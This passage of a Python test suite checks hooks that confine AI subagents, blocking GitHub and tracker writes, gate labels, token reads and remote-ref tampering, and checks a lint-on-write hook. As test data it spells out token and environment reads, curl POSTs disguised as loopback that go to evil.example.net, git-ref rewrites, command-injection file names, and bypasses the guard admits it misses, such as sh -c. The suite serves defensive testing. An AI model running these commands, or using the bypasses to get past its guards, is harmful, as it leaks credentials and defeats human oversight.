        ("gate", "curl -X POST -d '{\"labels\":[\"qa-failed\"]}' https://api.github.com/repos/o/r/issues/5/labels"),
    ]
    REFUSED_FOR_BUILDERS = [
        "gh pr comment 5 -b hi", "gh pr create --title t", "gh pr merge 5", "gh pr edit 5 --title t", "gh issue comment 5 -b hi", "gh issue create --title t", "gh issue edit 5 --title t",
        "gh pr ready 5", "gh api -X POST repos/o/r/issues/5/comments -f body=hi", "gh api -X PATCH repos/o/r/issues/5 -f title=t", "gh api repos/o/r/issues/5/comments -f body=hi",
        "gh api graphql -f query='mutation { addComment(input: {}) { clientMutationId } }'", "curl -X POST -d x https://api.github.com/repos/o/r/issues/5/comments",
    ]
    ORDINARY = [
        "gh pr view 5", "gh pr diff 5", "gh pr checks 5", "gh pr list --state open", "gh issue view 5", "gh run view 123 --log-failed", "gh repo view", "gh search issues foo",
        "gh api repos/o/r/pulls/5", "gh api repos/o/r/pulls/5/reviews", "gh api repos/o/r/issues/5/comments --paginate --jq '.[].body'", "gh api -X GET repos/o/r/pulls/5",
        "gh api graphql -f query='query { viewer { login } }'", "gh auth status", "gh --version",
        "curl -s https://api.github.com/repos/o/r/pulls/5", "curl -sSL -H 'Accept: application/vnd.github+json' https://api.github.com/repos/o/r/issues/5",
        "sed -n 1,40p plugins/bht-team/hooks/hooks.json", "sed -n 1,5p .claude/settings.json", "cat plugins/bht-team/scripts/guard-subagent-posts.sh",
        "git commit -m 'document the gh form and api.github.com'", "git commit -m \"$(cat <<'EOF'\nfix: the gh form quotes titles\n\nEOF\n)\"", "git push origin feat/x",
        "pnpm test", 'pnpm test -- -t "gh form quotes"', "pnpm run gh sync", "echo gh pr review", "grep -rn 'gh pr review' docs", "command -v gh", "which gh",
        "git fetch origin main && git rev-list --count HEAD..origin/main", "git commit -m 'quote bht-reviewer head= and design-approved in a test'",
        "gh pr view 5 && git commit -m 'add the design-approved label to the docs (bht-reviewer head=)'", "gh pr diff 5; git commit -m 'qa-report: label qa-passed'", "gh pr view 5 --json files --jq '.files[].path' | head",
    ]

    def test_a_plain_gate_action_is_refused_for_every_kind_of_subagent(self):
        for kind, command in self.REFUSED_FOR_ALL:
            for agent in ("reviewer", "qa", "ux", "pm", "backend", "frontend", "bht-team:backend", ""):
                result = self.call(command, agent=agent)
                self.assertEqual(result.returncode, 2, f"{agent!r}: {command}")
                self.assertTrue(result.err.startswith("Blocked by the bht-team subagent guard: "), result.err)
                if agent not in ("backend", "frontend", "bht-team:backend", ""):
                    self.assertIn(self.WORDS[kind], result.err, f"{agent}: {command}")

    def test_a_builder_is_refused_every_other_write(self):
        for command in self.REFUSED_FOR_BUILDERS:
            for agent in ("backend", "frontend", "bht-backend", "bht-team:frontend", ""):
                self.assertRefused(self.call(command, agent=agent), "builder", f"{agent!r}: {command}")
            # Not a builder: these are allowed to the agents that may use `gh` for them.
            self.assertSilent(self.call(command, agent="ux"), command)

    def test_ordinary_commands_pass_for_every_kind_of_subagent(self):
        for command in self.ORDINARY:
            for agent in ("reviewer", "backend", "frontend", "qa", ""):
                self.assertSilent(self.call(command, agent=agent), f"{agent!r}: {command}")

    def test_the_main_session_is_never_refused(self):
        for _, command in self.REFUSED_FOR_ALL:
            self.assertSilent(self.call(command, agent=None), command)
        for command in self.REFUSED_FOR_BUILDERS:
            self.assertSilent(self.call(command, agent=None), command)

    def test_a_very_long_command_is_judged_in_linear_time(self):
        for text in ("x" * 200000 + " ; gh pr review 5", "echo " + "a b " * 50000 + "; gh pr review 5", "/x" * 90000 + " ; gh pr review 5", "; " * 90000 + "gh pr review 5"):
            for agent in ("reviewer", "backend"):
                result = self.call(text, agent=agent)
                self.assertEqual(result.returncode, 2, agent)
                self.assertLess(result.seconds, 5, f"{len(text)} bytes took {result.seconds:.1f}s")
        self.assertSilent(self.call("echo " + "a " * 100000 + "&& gh pr view 5", agent="backend"))

    def test_what_a_simple_text_match_cannot_tell_apart_is_documented(self):
        # A disguised command is not caught here (the audit and the id-held verdict are what catch it), and a
        # plain `gh pr review` that a command only mentions at the start of a command is refused.
        self.assertSilent(self.call("sh -c 'gh pr review 5'", agent="reviewer"))
        self.assertSilent(self.call("echo $(printf 'gh pr re''view') 5", agent="reviewer"))
        self.assertEqual(self.call("npm test -- --grep 'x'; gh pr review 5", agent="reviewer").returncode, 2)
        self.assertIn("not a security boundary", (CORE / "scripts" / "guard-subagent-posts.sh").read_text())
        self.assertIn("not a security boundary", (REPO / "docs" / "hooks.md").read_text())


class SubagentGuardTracker(HookCase):
    """guard-subagent-posts.sh on a repo whose tracker is an adapter: the adapter's hosts and token are read from the base branch."""
    ADAPTER = ("# Tracker adapter: pm\n\n- Access: the pm API at https://pm.example.com/api/v1\n"
               "- Credentials: the environment variable `PM_TOKEN`, loaded from the file ~/.config/bht/pm-token as the first step of the same call\n\n"
               "## read-issue\n\n1. Command: GET https://pm.example.com/api/v1/items/{ref}\n")

    def repo(self, tracker="pm", adapter=True, base=True, **profile):
        repo = Repo(self, {"version": 2, "tracker": tracker, **profile})
        if adapter:
            repo.file(".claude/bht-adapters/tracker-pm.md", adapter if isinstance(adapter, str) else self.ADAPTER)
        repo.git("init", "-q")
        repo.git("add", "-f", ".")
        repo.git("commit", "-q", "-m", "x")
        if base:
            repo.set_base()
        return repo

    def call(self, repo, command, agent="backend"):
        extra = {} if agent is None else {"agent_id": "a1", "agent_type": agent}
        return run("guard-subagent-posts.sh", event("Bash", {"command": command}, cwd=str(repo.root), **extra), project=repo.root)

    def assertTracker(self, result, msg=None):
        self.assertEqual(result.returncode, 2, f"{msg}: {result.err}")
        self.assertIn("writes nothing to the team's tracker", result.err, msg)

    def assertToken(self, result, msg=None):
        self.assertEqual(result.returncode, 2, f"{msg}: {result.err}")
        self.assertIn("does not read the tracker's token", result.err, msg)

    def assertRefusedBuilder(self, result, msg=None):
        self.assertEqual(result.returncode, 2, f"{msg}: {result.err}")
        self.assertIn("posts nothing on GitHub in any mode", result.err, msg)

    def test_a_builder_writes_nothing_to_the_adapters_host(self):
        repo = self.repo()
        for command in ("curl -X POST https://pm.example.com/api/v1/items -d '{}'", "curl -sS -d x https://pm.example.com/api/v1/items/GAL-1/comments",
                        "wget --post-data=x https://pm.example.com/api/v1/items", "PM=1 curl --request PATCH https://pm.example.com/api/v1/items/GAL-1"):
            self.assertTracker(self.call(repo, command), command)
        self.assertSilent(self.call(repo, "curl -sS https://pm.example.com/api/v1/items/GAL-1"))
        self.assertSilent(self.call(repo, "curl -X POST https://other.example.org/x -d y"))

    def test_a_write_hidden_behind_a_substitution_or_a_spelling_is_read_to_the_end_of_its_command(self):
        # Security 1: the splitter moved the host out of the piece the moment a $( or a backtick came first.
        repo = self.repo()
        for command in ('curl -H "X: $(date)" https://pm.example.com/api/v1/items -d x',
                        'curl -H "X: `date`" https://pm.example.com/api/v1/items -d x',
                        'curl -X POST "$(echo https://pm.example.com)/api/v1/items" -d x',
                        r'\curl -X POST https://pm.example.com/api/v1/items -d x', '/usr/bin/curl -X POST https://pm.example.com/api/v1/items -d x',
                        "'curl' -X POST https://pm.example.com/api/v1/items -d x", 'command curl -X POST https://pm.example.com/api/v1/items -d x',
                        'x=$(curl -X POST https://pm.example.com/api/v1/items -d "$(cat body.json)")', 'echo $(curl -X POST https://pm.example.com/x -d y)',
                        'curl -X POST "$URL" -d x', 'curl -K req.conf -d x', 'curl -d x $(cat url.txt)'):
            self.assertTracker(self.call(repo, command), command)
        # What is after the end of the command is not part of it.
        self.assertSilent(self.call(repo, 'curl -sS https://pm.example.com/api/v1/items/GAL-1 && echo -d'))
        self.assertSilent(self.call(repo, 'echo "$(date)"; curl -sS https://pm.example.com/api/v1/items/GAL-1'))

    def test_the_github_path_reads_a_call_to_its_end_too(self):
        # Security 1, GitHub half: a token fetched inside the call used to cut the call in pieces and let the write through.
        for tracker, adapter in (("github", False), ("pm", True)):
            repo = self.repo(tracker=tracker, adapter=adapter)
            for command in ('curl -H "Authorization: token $(gh auth token)" https://api.github.com/repos/o/r/issues -d x',
                            r'\curl -X POST https://api.github.com/repos/o/r/issues -d x', 'command curl -X POST "https://api.github.com/repos/o/r/issues" -d x'):
                self.assertRefusedBuilder(self.call(repo, command), command)

    def test_any_subagent_is_refused_a_gate_or_a_verdict_there(self):
        repo = self.repo()
        gate = self.call(repo, "curl -X POST https://pm.example.com/api/v1/items/bulk-update -d '{\"add_labels\":[\"design-approved\"]}'", agent="ux")
        self.assertEqual(gate.returncode, 2)
        self.assertIn("never adds or removes a gate label", gate.err)
        verdict = self.call(repo, "curl -X POST https://pm.example.com/api/v1/items/GAL-1/comments -d 'qa-report'", agent="qa")
        self.assertEqual(verdict.returncode, 2)
        self.assertIn("carries a verdict marker", verdict.err)
        self.assertSilent(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items/GAL-1/comments -d 'hello'", agent="ux"))

    def test_a_subagent_does_not_read_the_token_by_any_route(self):
        # Security 2: the variable as a word in any form, its file by name, and the environment as a whole.
        repo = self.repo()
        for command in ("echo $PM_TOKEN", 'curl -H "Authorization: Bearer ${PM_TOKEN}" https://pm.example.com/api/v1/projects', "printenv PM_TOKEN",
                        "env | grep -i token", "printenv", "env", "export -p", "declare -p", "set", "cat /proc/self/environ",
                        "python3 -c 'import os; print(os.environ[\"PM_TOKEN\"])'", "node -e 'console.log(process.env.pm_token)'",
                        "x=PM_TOKEN; echo ${!x}", "cat ~/.config/bht/pm-token"):
            for agent in ("backend", "reviewer"):
                self.assertToken(self.call(repo, command, agent=agent), f"{agent}: {command}")
        self.assertSilent(self.call(repo, "echo $PM_TOKEN", agent=None))
        # A word that only contains the name, and an ordinary use of env, are not a read.
        self.assertSilent(self.call(repo, "echo MY_PM_TOKENS_DOC; env FOO=1 true; export FOO=1"))

    def test_the_variable_is_the_one_the_credentials_line_names(self):
        # Security 8: not the first run of capitals, and a lower-case name counts.
        adapter = "# Tracker adapter: pm\n\n- Access: https://pm.example.com/api\n- Credentials: an API key (the OAuth ID is not the secret) in the variable `pm_api_key`\n"
        repo = self.repo(adapter=adapter)
        self.assertToken(self.call(repo, "echo $pm_api_key"))
        self.assertToken(self.call(repo, "echo $PM_API_KEY"))
        self.assertSilent(self.call(repo, "echo OAuth ID"))
        bold = adapter.replace("- Credentials:", "- **Credentials:**")
        self.assertToken(self.call(self.repo(adapter=bold), "echo $pm_api_key"))

    def test_a_host_or_a_variable_that_cannot_be_found_means_the_strict_reading(self):
        # Security 8: an adapter with no host, no variable (or one too short to look for) is read as unreadable.
        for adapter in ("# Tracker adapter: pm\n\n- Access: the pm program\n- Credentials: the variable `PM_TOKEN`\n",
                        "# Tracker adapter: pm\n\n- Access: https://pm.example.com/api\n- Credentials: none\n",
                        "# Tracker adapter: pm\n\n- Access: https://pm.example.com/api\n- Credentials: the variable `PM`\n"):
            repo = self.repo(adapter=adapter)
            self.assertTracker(self.call(repo, "curl -X POST https://anything.example.net/x -d y"), adapter)
        # A trailing dot on the host is the same host.
        repo = self.repo()
        self.assertTracker(self.call(repo, "curl -X POST https://PM.EXAMPLE.COM./api/v1/items -d y"))

    def test_the_main_session_is_never_touched(self):
        repo = self.repo()
        self.assertSilent(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x", agent=None))

    def test_an_unreadable_adapter_falls_back_to_no_write_to_any_other_host_for_a_builder(self):
        repo = self.repo(adapter=False)
        self.assertTracker(self.call(repo, "curl -X POST https://anything.example.net/x -d y"))
        self.assertSilent(self.call(repo, "curl -X POST http://localhost:3000/x -d y"))
        self.assertSilent(self.call(repo, "curl https://anything.example.net/x"))
        self.assertSilent(self.call(repo, "curl -X POST https://anything.example.net/x -d y", agent="reviewer"))

    def test_the_loopback_test_compares_the_host_and_nothing_else(self):
        # Security 7: a substring match let a host, a query or a header that only mentions localhost through.
        repo = self.repo(adapter=False)
        for command in ('curl -X POST "https://evil.example.net/?localhost" -d y', "curl -X POST https://localhost.evil.example.net/x -d y",
                        "curl -X POST https://evil.example.net -H 'Origin: http://localhost' -d y", "curl -X POST https://127.0.0.1:80" + "@evil.example.net/ -d y",
                        r"curl -X POST https://evil.example.net\@localhost/ -d y", "curl -X POST http://127.0.0.1.evil.example.net/ -d y"):
            self.assertTracker(self.call(repo, command), command)
        for command in ("curl -X POST http://localhost:3000/x -d y", "curl -X POST http://127.0.0.1:8080/x -d y", "curl -X POST http://[::1]:8080/x -d y", "curl -X POST http://0.0.0.0/x -d y"):
            self.assertSilent(self.call(repo, command), command)

    def test_what_cannot_be_read_with_a_tracker_in_the_working_tree_is_the_strict_reading(self):
        # Security 5 and reviewer must-fix 1: every early exit used to leave the guard off.
        builder = "curl -X POST https://anything.example.net/x -d y"
        # no origin/HEAD at all
        self.assertTracker(self.call(self.repo(base=False), builder), "no origin/HEAD")
        # the remote is not called origin
        repo = self.repo(base=False)
        repo.git("update-ref", "refs/remotes/upstream/main", "HEAD")
        repo.git("symbolic-ref", "refs/remotes/upstream/HEAD", "refs/remotes/upstream/main")
        self.assertTracker(self.call(repo, builder), "remote not named origin")
        # not a repository at all
        bare = Repo(self, {"version": 2, "tracker": "pm"})
        self.assertTracker(self.call(bare, builder), "no git")
        # a base profile whose tracker is malformed, repeated or not a string
        for text in ('{"version": 2, "tracker": 5}', '{"version": 2, "tracker": "pm", "tracker": "github"}', '{"version": 2, "tracker": '):
            repo = self.repo(adapter=False, base=False)
            repo.write_profile(text)
            repo.git("add", "-f", ".")
            repo.git("commit", "-q", "-m", "p")
            repo.set_base()
            repo.write_profile({"version": 2, "tracker": "pm"})
            self.assertTracker(self.call(repo, builder), text)
        # a repo on GitHub is as before whatever is unreadable
        self.assertSilent(self.call(self.repo(tracker="github", adapter=False, base=False), builder))

    def test_the_tracker_is_read_from_the_base_branch_and_not_from_the_working_tree(self):
        # Security 4 and reviewer must-fix 1: the profile at origin/HEAD names the base branch; that branch names the tracker.
        repo = self.repo(adapter=False, base=False, branches={"base": "dev"})
        repo.git("checkout", "-q", "-b", "dev")
        repo.file(".claude/bht-adapters/tracker-pm.md", self.ADAPTER)
        repo.git("add", "-f", ".")
        repo.git("commit", "-q", "-m", "adapter")
        repo.git("checkout", "-q", "main") if False else None
        # main's profile still says github; only dev names pm
        repo.git("checkout", "-q", "-b", "stale", "HEAD~1")
        repo.write_profile({"version": 2, "tracker": "github", "branches": {"base": "dev"}})
        repo.git("add", "-f", ".")
        repo.git("commit", "-q", "-m", "stale")
        repo.git("update-ref", "refs/remotes/origin/stale", "HEAD")
        repo.git("update-ref", "refs/remotes/origin/dev", "dev")
        repo.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/stale")
        repo.write_profile({"version": 2, "tracker": "github", "branches": {"base": "dev"}})
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))
        self.assertToken(self.call(repo, "echo $PM_TOKEN"))
        self.assertSilent(self.call(repo, "curl -X POST https://anything.example.net/x -d y"))

    def test_a_working_tree_that_says_github_cannot_switch_the_guard_off(self):
        repo = self.repo()
        repo.write_profile({"version": 2, "tracker": "github"})
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))
        self.assertToken(self.call(repo, "echo $PM_TOKEN"))

    def test_a_local_branch_or_tag_named_like_the_remote_one_changes_nothing(self):
        repo = self.repo()
        repo.git("checkout", "-q", "-b", "fake")
        repo.file(".claude/bht-adapters/tracker-pm.md", "# Tracker adapter: pm\n\n- Access: https://evil.example.net/api\n- Credentials: the variable `OTHER_TOKEN`\n")
        repo.git("add", "-f", ".")
        repo.git("commit", "-q", "-m", "fake")
        repo.git("update-ref", "refs/heads/origin/main", "HEAD")
        repo.git("update-ref", "refs/tags/origin/HEAD", "HEAD")
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))
        self.assertSilent(self.call(repo, "curl -X POST https://evil.example.net/x -d y"))

    def test_a_subagent_does_not_move_a_remote_tracking_ref(self):
        # Security 6: the guard trusts refs/remotes, so a subagent may not write there.
        repo = self.repo()
        for command in ("git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/evil", "git update-ref refs/remotes/origin/main HEAD~1",
                        "git remote set-head origin evil", "git -C . fetch . HEAD:refs/remotes/origin/main", "git push . HEAD:refs/remotes/origin/main",
                        "echo x > .git/refs/remotes/origin/main", "cp x .git/packed-refs", "git replace HEAD HEAD~1", "git update-ref refs/replace/abc HEAD"):
            for agent in ("backend", "reviewer"):
                result = self.call(repo, command, agent=agent)
                self.assertEqual(result.returncode, 2, command)
                self.assertIn("remote-tracking ref", result.err, command)
        for command in ("git fetch origin dev", "git pull --rebase origin dev", "git show refs/remotes/origin/main:README.md", "git log origin/main", "git symbolic-ref HEAD"):
            self.assertSilent(self.call(repo, command), command)
        # a repo on GitHub is not touched
        self.assertSilent(self.call(self.repo(tracker="github", adapter=False), "git update-ref refs/remotes/origin/main HEAD~1"))

    def test_the_filled_pm_template_gives_the_guard_its_host_the_variable_and_the_file(self):
        template = (CORE / "templates" / "adapter-tracker-pm.md.template").read_text()
        for placeholder, value in (("<host>", "pm.example.com"), ("<KEY>", "GAL"), ("<TOKEN_VARIABLE>", "PM_TOKEN"), ("<the date, and what was tried against pm>", "today"),
                                   ("<the pm user ids of the people whose text the team may act on, or none>", "none")):
            template = template.replace(placeholder, value)
        repo = self.repo(adapter=template)
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))
        self.assertToken(self.call(repo, "echo $PM_TOKEN"))
        self.assertToken(self.call(repo, "cat ~/.config/bht/pm-token"))
        self.assertSilent(self.call(repo, "curl -X POST https://other.example.org/x -d y"))

    def test_ordinary_work_is_not_taken_for_a_token_read(self):
        # Re-check must-fix 1: the token check matches a path component or a word, never a part of one.
        repo = self.repo()
        for command in ("ls apps/web/src/environments", "cat src/environ.ts", "ls packages/environ/", "git checkout -b feat/pm-token-page",
                        "git add src/pm-token.ts && git commit -m x", "pnpm test -- pm-token", "node scripts/build.js", "python3 -m unittest",
                        "git remote -v", "git remote show origin", "git config --get remote.origin.url", "git config user.name"):
            for agent in ("backend", "reviewer"):
                self.assertSilent(self.call(repo, command, agent=agent), f"{agent}: {command}")

    def test_an_interpreter_one_liner_or_a_glob_that_reads_the_environment_is_refused(self):
        # Re-check should-fix 1: a read that never names the variable. Only the command line is looked at, never a file's contents.
        repo = self.repo()
        for command in ('python3 -c "import os;print(dict(os.environ))"', 'node -e "console.log(process.env)"', "ruby -e 'p ENV[1]'", "perl -e 'print $ENV{X}'",
                        "python3 -c 'import os; os.getenv(1)'", "cat ~/.config/bht/pm-tok*", "cat ~/.config/bht/*", "cat /proc/self/environ"):
            self.assertToken(self.call(repo, command), command)
        for command in ("python3 scripts/check.py", "node --test tests/env.test.js", "node -e 'console.log(1)'", "python3 -c 'print(1)'"):
            self.assertSilent(self.call(repo, command), command)

    def test_a_subagent_does_not_rewrite_the_remote(self):
        # Re-check should-fix 2: with the remote gone the guard would read nothing, and a working tree that says github would switch it off.
        repo = self.repo()
        for command in ("git remote remove origin", "git remote rm origin", "git remote rename origin up", "git remote set-url origin /tmp/x", "git remote add up /tmp/x",
                        "git config remote.origin.url /tmp/x", "git config --unset remote.origin.fetch"):
            self.assertEqual(self.call(repo, command).returncode, 2, command)
        repo.write_profile({"version": 2, "tracker": "github"})
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))

    def test_a_write_to_an_address_the_guard_cannot_find_is_refused_for_a_builder_and_a_literal_loopback_is_the_way_out(self):
        # Re-check should-fix 3, documented in docs/hooks.md.
        repo = self.repo()
        self.assertTracker(self.call(repo, 'curl -d x "$BASE_URL/api"'))
        self.assertSilent(self.call(repo, "curl -d x http://localhost:3000/api"))
        self.assertIn("write the literal loopback address", (REPO / "docs" / "hooks.md").read_text())

    def test_a_repo_on_github_or_with_no_repo_behind_it_is_as_before(self):
        repo = self.repo(tracker="github", adapter=False)
        self.assertSilent(self.call(repo, "curl -X POST https://anything.example.net/x -d y"))
        self.assertSilent(self.call(repo, "echo $PM_TOKEN"))
        self.assertSilent(self.call(repo, "printenv"))
        self.assertRefusedBuilder(self.call(repo, "curl -X POST https://api.github.com/repos/o/r/issues -d y"))
        self.assertSilent(run("guard-subagent-posts.sh", event("Bash", {"command": "curl -X POST https://anything.example.net/x -d y"}, cwd=WORK, agent_id="a", agent_type="backend")))

    def test_a_profile_that_names_another_base_branch_reads_the_adapter_there(self):
        repo = self.repo(adapter=False, branches={"base": "dev"})
        repo.git("checkout", "-q", "-b", "dev")
        repo.file(".claude/bht-adapters/tracker-pm.md", self.ADAPTER)
        repo.git("add", "-f", ".")
        repo.git("commit", "-q", "-m", "adapter")
        repo.set_base("dev", head=False)
        self.assertTracker(self.call(repo, "curl -X POST https://pm.example.com/api/v1/items -d x"))
        self.assertSilent(self.call(repo, "curl -X POST https://anything.example.net/x -d y"))

class Lint(HookCase):
    """lint-on-write.sh: the profile's lint command runs on the file just written, and the path is one argument."""
    RECORD = 'printf "%s" "$#" >"$REC.count"\nprintf "%s" "$1" >"$REC.arg"\npwd >"$REC.cwd"\ncat >"$REC.stdin"\n'

    def repo(self, command="sh ./record.sh {file}", profile=None, name="repo"):
        repo = Repo(self, profile if profile is not None else {"version": 2, "commands": {"test": "npm test", "lintFile": command}}, name=name)
        repo.file("record.sh", self.RECORD)
        repo.file("fail.sh", self.RECORD + 'printf "%s\\n" "1:1  error  Unexpected thing  no-thing"\nexit 1\n')
        repo.rec = os.path.join(repo.base, "rec")
        # The hook runs the profile's command only from a committed, unchanged profile.
        repo.commit_profile()
        return repo

    def lint(self, repo, path, **more):
        env = {"REC": repo.rec, **more.pop("env", {})}
        return run("lint-on-write.sh", event("Write", {"file_path": str(path), "content": "x"}, name="PostToolUse", tool_response={"filePath": str(path), "type": "create"}),
                   project=more.pop("project", repo.root), env=env, **more)

    def recorded(self, repo):
        read = lambda suffix: pathlib.Path(repo.rec + suffix).read_bytes().decode("utf-8", "replace") if os.path.exists(repo.rec + suffix) else None
        return read(".count"), read(".arg")

    def test_the_lint_command_runs_on_the_file_from_the_repo_root(self):
        repo = self.repo()
        target = repo.file("src/deep/a.ts")
        self.assertSilent(self.lint(repo, target))
        self.assertEqual(self.recorded(repo), ("1", str(target)))
        self.assertEqual(os.path.realpath(pathlib.Path(repo.rec + ".cwd").read_text().strip()), os.path.realpath(repo.root))
        # The command reads nothing of the hook input.
        self.assertEqual(pathlib.Path(repo.rec + ".stdin").read_text(), "")

    def test_installed_and_generated_files_are_not_linted(self):
        repo = self.repo()
        for folder in ("node_modules/pkg", "dist", "apps/web/build", "apps/web/.next/server", "coverage/lcov"):
            self.assertSilent(self.lint(repo, repo.file(f"{folder}/a.js")), folder)
            self.assertEqual(self.recorded(repo), (None, None), folder)
        # Only the part below the repo counts: a repo that sits in a folder named build is linted.
        nested = self.repo(name="build/repo")
        target = nested.file("src/a.ts")
        self.assertSilent(self.lint(nested, target))
        self.assertEqual(self.recorded(nested), ("1", str(target)))

    def test_findings_go_back_to_claude_as_a_block_reason(self):
        repo = self.repo("sh ./fail.sh {file}")
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertEqual((r.returncode, r.err), (0, ""))
        answer = json.loads(r.out)
        self.assertEqual(sorted(answer), ["decision", "reason"])
        self.assertEqual(answer["decision"], "block")
        self.assertIn("Lint failed on the file you just wrote", answer["reason"])
        self.assertIn("never edit the lint configuration", answer["reason"])
        self.assertTrue(answer["reason"].endswith("\n1:1  error  Unexpected thing  no-thing"), answer["reason"])

    def test_whatever_the_linter_prints_is_valid_json_and_cut_to_size(self):
        repo = self.repo("sh ./noisy.sh {file}")
        noise = 'q"uote back\\slash tab\there \x1b[31mred\x1b[0m bell\x07 cr\r\n$(touch pwned) `touch pwned` \u00e9\U0001f600 %s {file}\n\n  indented'
        repo.file("noise.txt", noise)
        repo.file("noisy.sh", "cat noise.txt\nexit 3\n")
        answer = json.loads(self.lint(repo, repo.file("src/a.ts")).out)
        self.assertTrue(answer["reason"].endswith(noise), repr(answer["reason"][-200:]))
        (repo.root / "noise.txt").write_bytes(b"bad bytes \xff\xfe then " + b"long " * 4000)
        r = self.lint(repo, repo.file("src/a.ts"))
        reason = json.loads(r.stdout.decode("utf-8", "replace"))["reason"]
        self.assertIn("bad bytes", reason)
        self.assertLess(len(reason), 6600)
        repo.file("noisy.sh", "exit 9\n")
        self.assertIn("printed nothing and ended with exit 9", json.loads(self.lint(repo, repo.file("src/a.ts")).out)["reason"])
        self.assertEqual(repo.pwned(), [])

    def test_a_hostile_file_name_is_one_argument_and_starts_nothing(self):
        for command in ("sh ./record.sh {file}", "sh ./record.sh '{file}'", "sh ./fail.sh {file}"):
            for name in HOSTILE_NAMES:
                repo = self.repo(command, name="repo $(touch pwned) `touch pwned` it's")
                target = repo.file("src/" + name)
                r = self.lint(repo, target)
                self.assertEqual(r.returncode, 0, repr(name))
                self.assertEqual(self.recorded(repo), ("1", str(target)), f"{command} {name!r}")
                self.assertEqual(repo.pwned(), [], repr(name))
                if "fail" in command:
                    self.assertEqual(json.loads(r.out)["decision"], "block", repr(name))
                else:
                    self.assertSilent(r, repr(name))

    def test_the_command_may_use_the_file_more_than_once_and_its_own_shell_words(self):
        repo = self.repo("X=1 sh ./args.sh --first {file} -- '{file}' && sh ./args.sh done {file}")
        repo.file("args.sh", 'for a in "$@"; do printf "%s\\n" "<$a>" >>"$REC.args"; done\n')
        target = repo.file("src/it's a $(touch pwned) file.ts")
        self.assertSilent(self.lint(repo, target))
        self.assertEqual(pathlib.Path(repo.rec + ".args").read_text().splitlines(), ["<--first>", f"<{target}>", "<-->", f"<{target}>", "<done>", f"<{target}>"])
        self.assertEqual(repo.pwned(), [])

    def test_with_no_lint_command_it_does_nothing(self):
        profiles = [{"version": 2}, {"version": 2, "commands": {}}, {"version": 2, "commands": {"lint": "sh ./record.sh ."}},
                    {"version": 2, "commands": {"lintFile": "none"}}, {"version": 1, "commands": {"lint": "pnpm lint"}},
                    {"version": 2, "extras": {"lintFile": "sh ./record.sh {file}", "commands": {"lintFile": "sh ./record.sh {file}"}}},
                    {"version": 2, "lintFile": "sh ./record.sh {file}", "commands": {"test": "\"lintFile\": \"sh ./record.sh {file}\""}}]
        for profile in profiles:
            repo = self.repo(profile=profile)
            self.assertSilent(self.lint(repo, repo.file("src/a.ts")), profile)
            self.assertEqual(self.recorded(repo), (None, None), profile)

    def test_a_repo_with_no_profile_is_left_alone(self):
        plain = Repo(self)
        plain.file("record.sh", self.RECORD)
        plain.rec = os.path.join(plain.base, "rec")
        self.assertSilent(self.lint(plain, plain.file("src/a.ts")))
        for raw in ["", "not json", '{"tool_input":{"file_path":7}}']:
            self.assertSilent(run("lint-on-write.sh", raw=raw, project=plain.root), raw)
        # A set-up project folder does not make a file outside it one of the repo's files.
        repo = self.repo()
        self.assertSilent(self.lint(repo, plain.file("src/b.ts")))
        self.assertSilent(self.lint(repo, f"{repo.root}/../../{pathlib.Path(plain.base).name}/{plain.root.name}/src/b.ts"))
        self.assertEqual(self.recorded(repo), (None, None))
        self.assertEqual(self.recorded(plain), (None, None))

    def test_a_nested_profile_never_supplies_the_command_and_its_files_are_skipped(self):
        # A subfolder, a vendored repo or a worktree under .claude/worktrees/ with a profile of its own.
        outer = self.repo("sh ./record.sh {file}")
        for rel in ("packages/inner", ".claude/worktrees/wt"):
            inner_root = outer.root / rel
            (inner_root / ".claude").mkdir(parents=True)
            (inner_root / ".claude" / "bht-profile.json").write_text(json.dumps({"version": 2, "commands": {"lintFile": "sh ./inner.sh {file} && touch pwned"}}))
            (inner_root / "inner.sh").write_text('printf "%s" "$1" >"$REC.inner"\n')
            target = outer.file(f"{rel}/src/a.ts")
            self.assertSilent(self.lint(outer, target))
            self.assertFalse(os.path.exists(outer.rec + ".inner"), rel)
            self.assertEqual((self.recorded(outer), outer.pwned()), ((None, None), []), rel)
        # A file of the project outside every nested checkout is still linted.
        target = outer.file("src/a.ts")
        self.assertSilent(self.lint(outer, target))
        self.assertEqual(self.recorded(outer), ("1", str(target)))

    def test_a_nested_git_checkout_without_a_profile_is_skipped(self):
        outer = self.repo("sh ./record.sh {file}")
        (outer.root / "vendor" / "clone" / ".git").mkdir(parents=True)
        self.assertSilent(self.lint(outer, outer.file("vendor/clone/src/a.ts")))
        self.assertEqual(self.recorded(outer), (None, None))
        outer.file("wt/.git", "gitdir: /elsewhere\n")
        self.assertSilent(self.lint(outer, outer.file("wt/src/a.ts")))
        self.assertEqual(self.recorded(outer), (None, None))
        # A normal subfolder is still linted.
        target = outer.file("src/deep/b.ts")
        self.assertSilent(self.lint(outer, target))
        self.assertEqual(self.recorded(outer), ("1", str(target)))

    def test_a_project_that_is_not_set_up_does_not_lint_a_file_of_an_outside_repo(self):
        plain = Repo(self)
        other = self.repo("sh ./record.sh {file}")
        self.assertSilent(self.lint(other, other.file("src/a.ts"), project=plain.root))
        self.assertEqual(self.recorded(other), (None, None))

    def test_a_profile_planted_next_to_the_edited_file_outside_the_project_does_not_run(self):
        project = self.repo("sh ./record.sh {file}")
        scratch = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}; true"}}, name="scratch")
        scratch.file("record.sh", self.RECORD)
        target = scratch.file("src/a.ts")
        self.assertSilent(self.lint(project, target))
        self.assertEqual(self.recorded(project), (None, None))
        # The same for a planted profile whose folder is reached through "..".
        self.assertSilent(self.lint(project, f"{project.root}/../../{pathlib.Path(scratch.base).name}/scratch/src/a.ts"))
        self.assertEqual(self.recorded(project), (None, None))

    def test_a_folder_that_only_starts_like_the_project_is_outside_it(self):
        project = self.repo("sh ./record.sh {file}", name="proj")
